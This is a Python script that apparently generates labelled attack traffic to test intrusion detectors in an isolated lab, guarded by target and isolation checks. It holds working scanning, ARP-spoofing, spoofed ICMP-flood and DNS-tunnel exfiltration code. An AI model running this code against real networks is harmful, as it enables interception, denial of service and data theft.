"""Runs one attack against the lab target and prints a ground-truth line.

    python attack.py syn_scan --target 172.30.0.20 --seed 1

The seed varies speed and size within each scenario, so repeated runs are not
copies of each other. The same seed always gives the same parameters.
"""
import argparse
import base64
import json
import random
import socket
import subprocess
import sys
import time

import guard

T1046, T1557, T1498, T1071 = "T1046", "T1557.002", "T1498.001", "T1071.004"


def _nmap(target, flags, ports, *extra):
    subprocess.run(["nmap", flags, "-Pn", "-n", "--max-retries", "1", "-p", ports, *extra, target],
                   check=True, stdout=subprocess.DEVNULL)


def _own_address(target):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.connect((target, 9))  # picks a source address; sends nothing
        return s.getsockname()[0]


def _scan(flags):
    def run(target, rng):
        ports = rng.choice([100, 300, 1000])
        # -T2 waits 0.4 s between probes, so keep that one short.
        speed = rng.choice(["-T4", "-T3", "-T2"])
        if speed == "-T2":
            ports = 100
        _nmap(target, flags, f"1-{ports}", speed)
        return {"ports": ports, "speed": speed}, [_own_address(target)]
    return run


def slow_scan(target, rng):
    """At 5 s or more a probe, a 60 s window never holds more than 12 ports."""
    delay = rng.choice([5, 6, 8])
    ports = 160 // delay
    _nmap(target, "-sS", f"1-{ports}", "--scan-delay", f"{delay}s", "--max-parallelism", "1")
    return {"ports": ports, "delay_seconds": delay}, [_own_address(target)]


def arp_spoof(target, rng):
    """Tell the target that the client's address belongs to the attacker, then undo it."""
    from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp

    victim = guard.check_target(target.rsplit(".", 1)[0] + ".10")
    iface = conf.route.route(target)[0]
    mine = get_if_hwaddr(iface)

    def mac_of(ip):
        answered, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), iface=iface, timeout=2, verbose=0)
        return answered[0][1].hwsrc

    victim_mac, target_mac = mac_of(victim), mac_of(target)
    count, gap = rng.choice([5, 10, 20]), rng.choice([0.5, 1.0, 2.0])
    lie = Ether(dst=target_mac) / ARP(op=2, psrc=victim, hwsrc=mine, pdst=target, hwdst=target_mac)
    sendp(lie, iface=iface, count=count, inter=gap, verbose=0)
    truth = Ether(dst=target_mac) / ARP(op=2, psrc=victim, hwsrc=victim_mac, pdst=target, hwdst=target_mac)
    sendp(truth, iface=iface, count=2, inter=0.5, verbose=0)
    # Alerts name the stolen address, so that is what an alert has to match.
    return {"replies": count, "gap_seconds": gap, "stolen_address": victim}, [victim]


def icmp_flood(target, rng):
    from scapy.all import ICMP, IP, send

    rate = guard.check_rate(rng.choice([20, 50, 100, 200]))
    seconds, spoofed = rng.choice([5, 10]), rng.random() < 0.5
    prefix = target.rsplit(".", 1)[0]
    sources = [f"{prefix}.{n}" for n in range(100, 200)] if spoofed else [_own_address(target)]
    packets = [IP(src=sources[i % len(sources)], dst=target) / ICMP(id=i, seq=1) for i in range(rate * seconds)]
    send(packets, inter=1 / rate, verbose=0)
    return ({"packets_per_second": rate, "seconds": seconds, "spoofed": spoofed},
            sources + ["multiple"] if spoofed else sources)


def dns_tunnel(target, rng):
    """Send random bytes out as encoded DNS names, over UDP or TCP."""
    from scapy.layers.dns import DNS, DNSQR

    encoding, size = rng.choice(["base32", "hex"]), rng.choice([10, 16, 30])
    rate, seconds, tcp = rng.choice([0.5, 2, 5, 10]), 40, rng.random() < 0.3
    encode = base64.b32encode if encoding == "base32" else base64.b16encode
    for _ in range(int(rate * seconds)):
        label = encode(rng.randbytes(size)).decode().rstrip("=").lower()
        query = bytes(DNS(id=rng.randrange(65536), rd=1, qd=DNSQR(qname=f"{label}.t.exfil.test", qtype="TXT")))
        kind = socket.SOCK_STREAM if tcp else socket.SOCK_DGRAM
        with socket.socket(socket.AF_INET, kind) as s:
            s.settimeout(1)
            s.connect((target, 53))
            s.sendall(len(query).to_bytes(2, "big") + query if tcp else query)
            s.recv(2048)
        time.sleep(1 / rate)
    return ({"encoding": encoding, "bytes_per_query": size, "queries_per_second": rate, "tcp": tcp},
            [_own_address(target)])


# name: (function, detector that should catch it, ATT&CK technique)
SCENARIOS = {
    "syn_scan": (_scan("-sS"), "scan", T1046),
    "fin_scan": (_scan("-sF"), "scan", T1046),
    "null_scan": (_scan("-sN"), "scan", T1046),
    "xmas_scan": (_scan("-sX"), "scan", T1046),
    "slow_scan": (slow_scan, "scan", T1046),
    "arp_spoof": (arp_spoof, "arp", T1557),
    "icmp_flood": (icmp_flood, "icmp", T1498),
    "dns_tunnel": (dns_tunnel, "dns", T1071),
}


def main(argv=None):
    parser = argparse.ArgumentParser()
    parser.add_argument("scenario", choices=SCENARIOS)
    parser.add_argument("--target", required=True)
    parser.add_argument("--seed", type=int, default=0)
    args = parser.parse_args(argv)
    try:
        target = guard.check_target(args.target)
        guard.check_isolated()
    except guard.OutsideLab as error:
        print(f"refusing to attack: {error}", file=sys.stderr)
        return 3

    run, detector, technique = SCENARIOS[args.scenario]
    start = time.time()
    params, names = run(target, random.Random(f"{args.scenario}-{args.seed}"))
    print(json.dumps({
        "scenario": args.scenario, "start": start, "end": time.time(),
        "source": _own_address(target), "target": target, "technique": technique,
        "detector": detector, "alert_must_name": names, "seed": args.seed, "params": params,
    }))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
